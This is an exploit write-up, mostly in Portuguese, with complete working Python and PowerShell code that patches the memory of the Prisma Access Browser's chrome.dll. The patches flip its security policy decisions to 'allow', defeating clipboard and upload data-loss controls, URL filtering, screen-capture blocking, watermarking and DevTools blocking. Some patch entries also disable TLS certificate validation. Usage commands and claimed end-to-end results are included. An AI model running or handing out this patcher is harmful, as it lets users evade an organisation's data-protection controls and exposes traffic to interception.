Exploit: PAB Multi-Policy In-Memory Patch (bypass nativo de policy)
O que é
Um patcher em memória que subverte o mecanismo de enforcement do Prisma Access Browser (Palo Alto). As decisões de segurança (DLP/clipboard, URL filtering, screen capture, watermark, DevTools, upload) retornadas pela extensão de policy são desserializadas e aplicadas dentro do chrome.dll do processo principal — que roda no mesmo contexto do usuário e aceita leitura/escrita de memória pelo mesmo usuário, sem verificação de integridade do código.

Em vez de quebrar o fluxo inteiro, o exploit troca apenas a instrução final que carrega a decisão já parseada, transformando deny/block em allow. O binário em disco permanece intacto; a adulteração ocorre só na imagem mapeada.

Mecanismo
Descoberta do processo — localiza PrismaAccessBrowser.exe principal (exclui filhos com --type=), ranking por sessão, nº de filhos e janela ativa.
Localização do módulo — CreateToolhelp32Snapshot acha base ASLR + caminho do chrome.dll.
Seleção de build — o caminho escolhe o manifest de RVAs específico (151.26.5.170 ou 151.26.6.174); build desconhecido é recusado.
Preflight — ReadProcessMemory compara bytes vivos com o original esperado; qualquer byte inesperado aborta.
Write — VirtualProtectEx (PAGE_EXECUTE_READWRITE) → WriteProcessMemory (substituição de mesmo tamanho, footprint preservado com NOPs) → FlushInstructionCache → restaura proteção original.
Verificação — releitura confirma igualdade byte a byte; rollback manual via restore_multi_policy_patches.ps1 (ou fechar o browser).
Exemplo clipboard:

; original — carrega enum parseada do ClipboardEventDecision
0x18350A15E  8B842480000000   mov eax, dword [rsp+0x80]
; patch — força enum interna allow=1, footprint preservado com NOPs
0x18350A15E  B8010000009090   mov eax, 1 ; nop ; nop
Código
1. pab_pin_patch.py — primitivas de baixo nível (processo/memória)
import argparse
import ctypes
import time
from ctypes import wintypes


PROCESS_QUERY_INFORMATION = 0x0400
PROCESS_VM_OPERATION = 0x0008
PROCESS_VM_READ = 0x0010
PROCESS_VM_WRITE = 0x0020
TH32CS_SNAPMODULE = 0x00000008
TH32CS_SNAPMODULE32 = 0x00000010
PAGE_EXECUTE_READWRITE = 0x40
MAX_PATH = 260

PATCHES = {
    "gate": {
        "rva": 0x3375BB5,
        "original": bytes.fromhex("0F842A040000"),
        # Replace JE +0x42A with JMP +0x42B; trailing NOP preserves footprint.
        "patched": bytes.fromhex("E92B04000090"),
    },
    "error-zero": {
        "rva": 0x3375B4E,
        "original": bytes.fromhex("4489C6"),  # mov esi, r8d
        "patched": bytes.fromhex("31F690"),   # xor esi, esi; nop
    },
    "net-authority-zero": {
        "rva": 0xAFBDD71,
        "original": bytes.fromhex("B836FFFFFF"),  # mov eax, ERR_CERT_AUTHORITY_INVALID (-202)
        "patched": bytes.fromhex("31C0909090"),   # xor eax, eax; nop*3 (net::OK)
    },
    "proxy-cert-zero": {
        "rva": 0xAEFCF58,
        "original": bytes.fromhex("B878FFFFFF"),  # mov eax, ERR_PROXY_CERTIFICATE_INVALID (-136)
        "patched": bytes.fromhex("31C0909090"),   # xor eax, eax; nop*3 (net::OK)
    },
    "proxy-connect-result-zero": {
        "rva": 0xAEFCED9,
        "original": bytes.fromhex("89D3"),  # mov ebx, edx (proxy TLS connect result)
        "patched": bytes.fromhex("31DB"),   # xor ebx, ebx (take normal-success path)
    },
    "talon-extension-allow-poc": {
        "rva": 0xFDAE708,
        "original": b"gdhaibkimkeghllnpodfpoamchapggea",
        "patched": b"jcjmlpnbbpojfhcpmfdobgkgneopkdci",
    },
    "traffic-browsing-device": {
        "rva": 0x34F6081,
        # mov r8d,[rsp+58h]; dec r8d (parsed browsing enum, converted to 0..2)
        "original": bytes.fromhex("448B44245841FFC8"),
        # mov r8d,2; nop*2 (force Talon device trust only for browsing)
        "patched": bytes.fromhex("41B8020000009090"),
    },
    "traffic-services-device": {
        "rva": 0x34F6076,
        # mov ecx,[rsp+5Ch]; dec ecx (parsed services enum, converted to 0..2)
        "original": bytes.fromhex("8B4C245CFFC9"),
        # mov ecx,2; nop (force Talon device trust only for services)
        "patched": bytes.fromhex("B90200000090"),
    },
    "traffic-authorities-empty": {
        "rva": 0x34F69DF,
        # jne non-empty-certificate-vector path in authorities.setForTraffic
        "original": bytes.fromhex("755D"),
        # fall through to the empty vector path (reset authorities for that traffic type)
        "patched": bytes.fromhex("9090"),
    },
    "dlp-copy-allow": {
        "rva": 0x349CA91,
        # mov eax,[rsp+80h] — parsed ClipboardEventDecision (internal allow=1)
        "original": bytes.fromhex("8B842480000000"),
        # mov eax,1; nop*2 — shared onCopy/onPaste/onDrag/onDrop decision sink
        "patched": bytes.fromhex("B8010000009090"),
    },
    "dlp-copy-decision-1": {
        "rva": 0x349CA91,
        "original": bytes.fromhex("8B842480000000"),
        "patched": bytes.fromhex("B8010000009090"),
    },
    "dlp-copy-decision-2": {
        "rva": 0x349CA91,
        "original": bytes.fromhex("8B842480000000"),
        "patched": bytes.fromhex("B8020000009090"),
    },
    "dlp-copy-decision-3": {
        "rva": 0x349CA91,
        "original": bytes.fromhex("8B842480000000"),
        "patched": bytes.fromhex("B8030000009090"),
    },
}


class MODULEENTRY32W(ctypes.Structure):
    _fields_ = [
        ("dwSize", wintypes.DWORD),
        ("th32ModuleID", wintypes.DWORD),
        ("th32ProcessID", wintypes.DWORD),
        ("GlblcntUsage", wintypes.DWORD),
        ("ProccntUsage", wintypes.DWORD),
        ("modBaseAddr", ctypes.POINTER(ctypes.c_byte)),
        ("modBaseSize", wintypes.DWORD),
        ("hModule", wintypes.HMODULE),
        ("szModule", wintypes.WCHAR * 256),
        ("szExePath", wintypes.WCHAR * MAX_PATH),
    ]


kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
kernel32.CreateToolhelp32Snapshot.restype = wintypes.HANDLE
kernel32.OpenProcess.restype = wintypes.HANDLE


def find_chrome(pid: int) -> tuple[int, str]:
    snapshot = kernel32.CreateToolhelp32Snapshot(
        TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid
    )
    if snapshot == wintypes.HANDLE(-1).value:
        raise ctypes.WinError(ctypes.get_last_error())
    try:
        entry = MODULEENTRY32W()
        entry.dwSize = ctypes.sizeof(entry)
        if not kernel32.Module32FirstW(snapshot, ctypes.byref(entry)):
            raise ctypes.WinError(ctypes.get_last_error())
        while True:
            if entry.szModule.lower() == "chrome.dll":
                return ctypes.cast(entry.modBaseAddr, ctypes.c_void_p).value, entry.szExePath
            if not kernel32.Module32NextW(snapshot, ctypes.byref(entry)):
                break
    finally:
        kernel32.CloseHandle(snapshot)
    raise RuntimeError("chrome.dll not found")


def open_process(pid: int, write: bool) -> int:
    access = PROCESS_QUERY_INFORMATION | PROCESS_VM_READ
    if write:
        access |= PROCESS_VM_OPERATION | PROCESS_VM_WRITE
    handle = kernel32.OpenProcess(access, False, pid)
    if not handle:
        raise ctypes.WinError(ctypes.get_last_error())
    return handle


def read(handle: int, address: int, length: int) -> bytes:
    buffer = ctypes.create_string_buffer(length)
    count = ctypes.c_size_t()
    if not kernel32.ReadProcessMemory(
        handle, ctypes.c_void_p(address), buffer, length, ctypes.byref(count)
    ):
        raise ctypes.WinError(ctypes.get_last_error())
    return buffer.raw[: count.value]


def write(handle: int, address: int, data: bytes) -> None:
    old_protect = wintypes.DWORD()
    if not kernel32.VirtualProtectEx(
        handle,
        ctypes.c_void_p(address),
        len(data),
        PAGE_EXECUTE_READWRITE,
        ctypes.byref(old_protect),
    ):
        raise ctypes.WinError(ctypes.get_last_error())
    try:
        count = ctypes.c_size_t()
        if not kernel32.WriteProcessMemory(
            handle,
            ctypes.c_void_p(address),
            data,
            len(data),
            ctypes.byref(count),
        ) or count.value != len(data):
            raise ctypes.WinError(ctypes.get_last_error())
        if not kernel32.FlushInstructionCache(handle, ctypes.c_void_p(address), len(data)):
            raise ctypes.WinError(ctypes.get_last_error())
    finally:
        restored = wintypes.DWORD()
        kernel32.VirtualProtectEx(
            handle,
            ctypes.c_void_p(address),
            len(data),
            old_protect.value,
            ctypes.byref(restored),
        )


def main() -> None:
    parser = argparse.ArgumentParser(description="Reversible Prisma Browser certificate verification patch")
    parser.add_argument("mode", choices=("status", "apply", "revert"))
    parser.add_argument("pid", type=int, help="target PrismaAccessBrowser PID")
    parser.add_argument("--strategy", choices=tuple(PATCHES), default="gate")
    parser.add_argument("--wait-seconds", type=float, default=0.0, help="wait for chrome.dll to load")
    args = parser.parse_args()

    selected = PATCHES[args.strategy]
    patch_rva = selected["rva"]
    original = selected["original"]
    patched = selected["patched"]
    deadline = time.monotonic() + max(0.0, args.wait_seconds)
    while True:
        try:
            base, path = find_chrome(args.pid)
            break
        except RuntimeError:
            if time.monotonic() >= deadline:
                raise
            time.sleep(0.05)
    if "151.26.5.170" not in path:
        raise SystemExit(f"unsupported chrome.dll build: {path}")
    address = base + patch_rva
    handle = open_process(args.pid, args.mode != "status")
    try:
        current = read(handle, address, len(original))
        state = "original" if current == original else "patched" if current == patched else "unexpected"
        print(
            f"pid={args.pid} strategy={args.strategy} module={path} base=0x{base:X} "
            f"address=0x{address:X} bytes={current.hex().upper()} state={state}"
        )
        if args.mode == "apply":
            if current != original:
                raise SystemExit("refusing apply: original bytes do not match")
            write(handle, address, patched)
            print(f"applied={read(handle, address, len(patched)) == patched}")
        elif args.mode == "revert":
            if current != patched:
                raise SystemExit("refusing revert: patched bytes do not match")
            write(handle, address, original)
            print(f"reverted={read(handle, address, len(original)) == original}")
    finally:
        kernel32.CloseHandle(handle)


if __name__ == "__main__":
    main()
2. pab_multi_policy_patch.py — motor multi-policy (manifest por build)
import argparse
import json
import sys
import time

from pab_pin_patch import find_chrome, kernel32, open_process, read, write


BUILD_RVAS = {
    "151.26.5.170": {
        "clipboard": 0x349CA91,
        "boolean-allow": 0x34995CA,
        "upload": 0x3498D96,
        "screen-capture": 0x349F580,
        "url-filtering": 0x377B19A,
        "navigation-capture": 0x377A470,
        "navigation-capture-rdp": 0x377A4BC,
        "navigation-watermark": 0x377A5F9,
        "nav-devtools-block-off": 0x377A6F0,
    },
    "151.26.6.174": {
        "clipboard": 0x350A15E,
        "boolean-allow": 0x35064BF,
        "upload": 0x3505BEB,
        "screen-capture": 0x350D510,
        "url-filtering": 0x37E78EA,
        "navigation-capture": 0x37E6B74,
        "navigation-capture-rdp": 0x37E6BC0,
        "navigation-watermark": 0x37E6D49,
        "nav-devtools-block-off": 0x37E6DF4,
    },
}

# Native patchpoints recovered from chrome.dll for the supported PAB build.
# Each replacement preserves the original instruction footprint.
PATCHES = {
    "clipboard": {
        "rva": 0x349CA91,
        "original": bytes.fromhex("8B842480000000"),
        "patched": bytes.fromhex("B8010000009090"),
        "scope": ["copy", "paste", "drag", "drop"],
        "note": "Shared ClipboardDecision sink; force internal allow=1.",
    },
    "boolean-allow": {
        "rva": 0x34995CA,
        "original": bytes.fromhex("8A00"),
        "patched": bytes.fromhex("B001"),
        "scope": ["print", "print-content", "before-download", "decrypt"],
        "note": "Shared {allow: bool} response parser; force allow=true.",
    },
    "upload": {
        "rva": 0x3498D96,
        "original": bytes.fromhex("8A842480000000"),
        "patched": bytes.fromhex("B0019090909090"),
        "scope": ["upload"],
        "note": "UploadResponse sink; force allow=true and preserve remaining response fields.",
    },
    "screen-capture": {
        "rva": 0x349F580,
        "original": bytes.fromhex("8A4424380FB74C2439"),
        "patched": bytes.fromhex("B00131C99090909090"),
        "scope": ["screen-capture", "tab-capture"],
        "note": "Force allow=true and clear optional secureOnly representation.",
    },
    "url-filtering": {
        "rva": 0x377B19A,
        "original": bytes.fromhex("C70602000000"),
        "patched": bytes.fromhex("C70601000000"),
        "scope": ["navigation-request", "navigation-response"],
        "note": "urlFiltering.Result parser; map DENY=2 to ALLOW=1 while preserving navigation metadata.",
    },
    "navigation-capture": {
        "rva": 0x377A470,
        "original": bytes.fromhex("0FB600"),
        "patched": bytes.fromhex("31C090"),
        "scope": ["navigation-params-block-screen-capture"],
        "note": "Force blockScreenCapture value=false; following OR 0x100 preserves optional-field presence.",
    },
    "navigation-capture-rdp": {
        "rva": 0x377A4BC,
        "original": bytes.fromhex("0FB600"),
        "patched": bytes.fromhex("31C090"),
        "scope": ["navigation-params-block-screen-capture-on-rdp"],
        "note": "Force blockScreenCaptureOnRdp value=false; following OR 0x100 preserves optional-field presence.",
    },
    "navigation-watermark": {
        "rva": 0x377A5F9,
        "original": bytes.fromhex("7469"),
        "patched": bytes.fromhex("EB69"),
        "scope": ["navigation-params-watermark-url"],
        "note": "Skip watermarkUrl parsing before string allocation; optional field remains absent.",
    },
    "nav-devtools-block-off": {
        "rva": 0x377A6F0,
        "original": bytes.fromhex("0FB600"),
        "patched": bytes.fromhex("31C090"),
        "scope": ["navigation-params-blockDevtools"],
        "note": "Force optional NavigationParams.blockDevtools=false while preserving presence.",
    },
}


def state_for(current: bytes, spec: dict) -> str:
    if current == spec["original"]:
        return "original"
    if current == spec["patched"]:
        return "patched"
    return "unexpected"


def snapshot(
    handle: int, base: int, selected: list[str], active_patches: dict[str, dict]
) -> list[dict]:
    result = []
    for name in selected:
        spec = active_patches[name]
        address = base + spec["rva"]
        current = read(handle, address, len(spec["original"]))
        result.append(
            {
                "feature": name,
                "scope": spec["scope"],
                "rva": f"0x{spec['rva']:X}",
                "address": f"0x{address:X}",
                "bytes": current.hex().upper(),
                "state": state_for(current, spec),
                "note": spec["note"],
            }
        )
    return result


def main() -> None:
    parser = argparse.ArgumentParser(
        description="Prisma Access Browser multi-policy in-memory patcher"
    )
    parser.add_argument("mode", choices=("status", "apply", "revert"))
    parser.add_argument("pid", type=int, help="main PrismaAccessBrowser PID")
    parser.add_argument(
        "--features",
        nargs="+",
        choices=tuple(PATCHES),
        default=list(PATCHES),
        help="patch subset; default: every statically validated patchpoint",
    )
    parser.add_argument("--wait-seconds", type=float, default=0.0)
    parser.add_argument(
        "--approve-no-rollback",
        action="store_true",
        help="required for apply; confirms partial/applied state will not be auto-restored",
    )
    args = parser.parse_args()

    if args.mode == "apply" and not args.approve_no_rollback:
        raise SystemExit("apply requires --approve-no-rollback")

    selected = list(dict.fromkeys(args.features))
    deadline = time.monotonic() + max(0.0, args.wait_seconds)
    while True:
        try:
            base, module_path = find_chrome(args.pid)
            break
        except RuntimeError:
            if time.monotonic() >= deadline:
                raise
            time.sleep(0.05)

    active_build = next(
        (build for build in BUILD_RVAS if build in module_path), None
    )
    if active_build is None:
        raise SystemExit(f"unsupported chrome.dll build: {module_path}")

    active_patches = {
        name: {**spec, "rva": BUILD_RVAS[active_build][name]}
        for name, spec in PATCHES.items()
    }

    handle = open_process(args.pid, args.mode != "status")
    report = {
        "pid": args.pid,
        "mode": args.mode,
        "module": module_path,
        "module_base": f"0x{base:X}",
        "supported_build": active_build,
        "automatic_rollback": False,
        "requested_features": selected,
        "preflight": [],
        "operations": [],
        "final": [],
        "success": False,
    }
    exit_code = 0
    try:
        report["preflight"] = snapshot(handle, base, selected, active_patches)
        unexpected = [x["feature"] for x in report["preflight"] if x["state"] == "unexpected"]
        if unexpected:
            report["error"] = "unexpected bytes: " + ", ".join(unexpected)
            exit_code = 2
        elif args.mode == "status":
            report["success"] = True
        else:
            target_key = "patched" if args.mode == "apply" else "original"
            expected_state = "original" if args.mode == "apply" else "patched"
            for name in selected:
                spec = active_patches[name]
                address = base + spec["rva"]
                current = read(handle, address, len(spec["original"]))
                state = state_for(current, spec)
                if state == target_key:
                    report["operations"].append(
                        {"feature": name, "result": "already-" + target_key}
                    )
                    continue
                if state != expected_state:
                    report["operations"].append(
                        {"feature": name, "result": "refused", "state": state}
                    )
                    report["error"] = f"refusing {args.mode}: {name} state={state}"
                    exit_code = 3
                    break
                try:
                    write(handle, address, spec[target_key])
                    verified = read(handle, address, len(spec[target_key])) == spec[target_key]
                    report["operations"].append(
                        {"feature": name, "result": "written", "verified": verified}
                    )
                    if not verified:
                        report["error"] = f"verification failed: {name}"
                        exit_code = 4
                        break
                except Exception as exc:
                    # Intentionally retain all earlier writes. No implicit rollback.
                    report["operations"].append(
                        {"feature": name, "result": "write-error", "error": str(exc)}
                    )
                    report["error"] = f"partial state retained after error: {name}"
                    exit_code = 5
                    break
            report["success"] = exit_code == 0
        report["final"] = snapshot(handle, base, selected, active_patches)
    finally:
        kernel32.CloseHandle(handle)

    print(json.dumps(report, ensure_ascii=False, separators=(",", ":")))
    raise SystemExit(exit_code)


if __name__ == "__main__":
    main()
3. poc_multi_policy_bypass_no_rollback.ps1 — orquestração
[CmdletBinding()]
param(
    [int]$BrowserPid = 0,

    [ValidateSet('clipboard', 'boolean-allow', 'upload', 'screen-capture', 'url-filtering', 'navigation-capture', 'navigation-capture-rdp', 'navigation-watermark', 'nav-devtools-block-off')]
    [string[]]$Features = @('clipboard', 'boolean-allow', 'upload', 'screen-capture', 'url-filtering', 'navigation-capture', 'navigation-capture-rdp', 'navigation-watermark', 'nav-devtools-block-off'),

    [switch]$ApproveLiveSessionRisk,

    [switch]$ApproveNoRollback,

    [switch]$StatusOnly,

    [string]$EvidenceDirectory = ''
)

$ErrorActionPreference = 'Stop'

if ([string]::IsNullOrWhiteSpace($EvidenceDirectory)) {
    $EvidenceDirectory = Join-Path $PSScriptRoot 'evidence'
}

if (-not $StatusOnly -and (-not $ApproveLiveSessionRisk -or -not $ApproveNoRollback)) {
    throw 'Both -ApproveLiveSessionRisk and -ApproveNoRollback are required.'
}

function Resolve-PrismaMainProcess {
    param([int]$RequestedPid)

    $allPrisma = @(
        Get-CimInstance Win32_Process -Filter "Name='PrismaAccessBrowser.exe'"
    )
    if ($allPrisma.Count -eq 0) {
        throw 'No PrismaAccessBrowser.exe process found.'
    }

    if ($RequestedPid -gt 0) {
        $requested = @($allPrisma | Where-Object { $_.ProcessId -eq $RequestedPid })
        if ($requested.Count -ne 1) {
            throw "Requested Prisma PID not found: $RequestedPid"
        }
        if ([string]$requested[0].CommandLine -match '(?:^|\s)--type=') {
            throw "Requested PID $RequestedPid is a Chromium child process, not the main browser process."
        }
        $native = Get-Process -Id $RequestedPid -ErrorAction Stop
        return [pscustomobject]@{
            Mode = 'explicit'
            ProcessId = [int]$requested[0].ProcessId
            ParentProcessId = [int]$requested[0].ParentProcessId
            SessionId = [int]$native.SessionId
            ChildCount = @($allPrisma | Where-Object { $_.ParentProcessId -eq $RequestedPid }).Count
            HasWindow = $native.MainWindowHandle -ne 0
            CommandLine = [string]$requested[0].CommandLine
        }
    }

    $currentSessionId = (Get-Process -Id $PID -ErrorAction Stop).SessionId
    $candidates = @(
        foreach ($entry in $allPrisma) {
            $commandLine = [string]$entry.CommandLine
            if ([string]::IsNullOrWhiteSpace($commandLine) -or $commandLine -match '(?:^|\s)--type=') {
                continue
            }
            $native = Get-Process -Id $entry.ProcessId -ErrorAction SilentlyContinue
            if (-not $native) {
                continue
            }
            [pscustomobject]@{
                Mode = 'automatic'
                ProcessId = [int]$entry.ProcessId
                ParentProcessId = [int]$entry.ParentProcessId
                SessionId = [int]$native.SessionId
                ChildCount = @($allPrisma | Where-Object { $_.ParentProcessId -eq $entry.ProcessId }).Count
                HasWindow = $native.MainWindowHandle -ne 0
                StartTime = $native.StartTime
                CommandLine = $commandLine
            }
        }
    )
    if ($candidates.Count -eq 0) {
        throw 'Prisma processes found, but no main browser process was identified.'
    }

    $sameSession = @($candidates | Where-Object { $_.SessionId -eq $currentSessionId })
    if ($sameSession.Count -gt 0) {
        $candidates = $sameSession
    }

    $selected = $candidates |
        Sort-Object `
            @{ Expression = 'ChildCount'; Descending = $true },
            @{ Expression = 'HasWindow'; Descending = $true },
            @{ Expression = 'StartTime'; Descending = $true } |
        Select-Object -First 1

    if ($selected.ChildCount -eq 0 -and $candidates.Count -gt 1) {
        throw 'Multiple main-process candidates found without child-process evidence; use -BrowserPid explicitly.'
    }
    return $selected
}

$target = Resolve-PrismaMainProcess -RequestedPid $BrowserPid
$BrowserPid = [int]$target.ProcessId
Write-Host "Prisma main PID: $BrowserPid ($($target.Mode), children=$($target.ChildCount), session=$($target.SessionId))"

$pythonCandidates = @(
    'C:\Users\rbjes\AppData\Local\Python\pythoncore-3.14-64\python.exe',
    'python.exe'
)
$python = $null
foreach ($candidate in $pythonCandidates) {
    if (Get-Command $candidate -ErrorAction SilentlyContinue) {
        $python = $candidate
        break
    }
}
if (-not $python) {
    throw 'Python runtime not found.'
}

$patcher = Join-Path $PSScriptRoot 'pab_multi_policy_patch.py'
if (-not (Test-Path -LiteralPath $patcher)) {
    throw "Patcher not found: $patcher"
}

New-Item -ItemType Directory -Path $EvidenceDirectory -Force | Out-Null
$timestamp = Get-Date -Format 'yyyyMMdd-HHmmss'
$mode = if ($StatusOnly) { 'status' } else { 'apply' }
$evidencePath = Join-Path $EvidenceDirectory "multi-policy-$mode-no-rollback-$timestamp.json"

$arguments = @(
    $patcher,
    $mode,
    $BrowserPid
)
if (-not $StatusOnly) {
    $arguments += '--approve-no-rollback'
}
$arguments += '--features'
$arguments += $Features

$previousErrorActionPreference = $ErrorActionPreference
try {
    # Windows PowerShell promotes native stderr to ErrorRecord. Keep it inside
    # $raw so unsupported-build/preflight failures still produce JSON evidence.
    $ErrorActionPreference = 'Continue'
    $raw = & $python @arguments 2>&1 | Out-String
    $exitCode = $LASTEXITCODE
}
finally {
    $ErrorActionPreference = $previousErrorActionPreference
}

try {
    $result = $raw.Trim() | ConvertFrom-Json
    $result | Add-Member -NotePropertyName targetDiscovery -NotePropertyValue $target -Force
    $result | ConvertTo-Json -Depth 10 | Set-Content -LiteralPath $evidencePath -Encoding UTF8
}
catch {
    [pscustomobject]@{
        pid = $BrowserPid
        features = $Features
        automaticRollback = $false
        targetDiscovery = $target
        exitCode = $exitCode
        rawOutput = $raw.Trim()
    } | ConvertTo-Json -Depth 5 | Set-Content -LiteralPath $evidencePath -Encoding UTF8
}

Write-Host "Evidence: $evidencePath"
if ($StatusOnly) {
    Write-Host 'Status-only mode: no process memory was modified.'
}
else {
    Write-Host 'Automatic rollback: DISABLED'
    Write-Host 'Patches remain active until explicit restore or process termination.'
}

if ($exitCode -ne 0) {
    throw "Patcher failed with exit code $exitCode. Any earlier successful writes remain active; inspect evidence."
}

if (-not $result) {
    throw 'Patcher returned success but its JSON result could not be parsed; inspect evidence.'
}

$result.final | Format-Table feature, state, bytes -AutoSize
Uso
# aplicar tudo (requer sessão ativa do PAB)
.\poc_multi_policy_bypass_no_rollback.ps1 -ApproveLiveSessionRisk -ApproveNoRollback

# subset
.\poc_multi_policy_bypass_no_rollback.ps1 -Features clipboard,url-filtering,screen-capture -ApproveLiveSessionRisk -ApproveNoRollback

# checar estado (read-only)
.\poc_multi_policy_bypass_no_rollback.ps1 -StatusOnly

# rollback manual
.\restore_multi_policy_patches.ps1 -BrowserPid <MAIN_PID>
Controles do PoC: build desconhecido → recusado; byte inesperado → recusado; PID filho/renderer → recusado; patch parcial → evidenciado (não oculto); footprint preservado com NOPs; binário em disco nunca tocado; status-only usa só query/read; rollback explícito disponível.

Resultado E2E já validado: clipboard (robots.txt → Notepad, mensagem DLP ausente), URL filtering (harness loopback carregado), DevTools (F12 abre), screen capture (captura gerada).
